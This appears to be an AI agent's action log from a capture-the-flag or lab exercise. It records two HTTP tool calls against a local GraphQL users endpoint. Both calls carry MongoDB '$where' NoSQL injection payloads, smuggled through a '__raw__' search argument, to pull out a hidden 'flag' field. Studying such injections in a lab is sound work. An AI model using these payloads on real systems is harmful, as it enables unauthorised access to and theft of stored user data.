# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"where_key_count","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"Object.keys(this).length \u003e 5\\\\\\\"}}\\\", options: \\\"{\\\\\\\"limit\\\\\\\": 100}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 $where 统计文档字段数 \u003e5 的记录，检查是否存在带隐藏字段（如 flag）的文档","tool_name":"do_http_request"},{"identifier":"where_flag_nonempty","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"this.flag \u0026\u0026 this.flag.length \u003e 0\\\\\\\"}}\\\", options: \\\"{\\\\\\\"limit\\\\\\\": 100}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 $where 直接筛选 flag 非空的文档，确认集合内是否存在任何 flag 值","tool_name":"do_http_request"}],"identifier":"where_field_scan"}
```

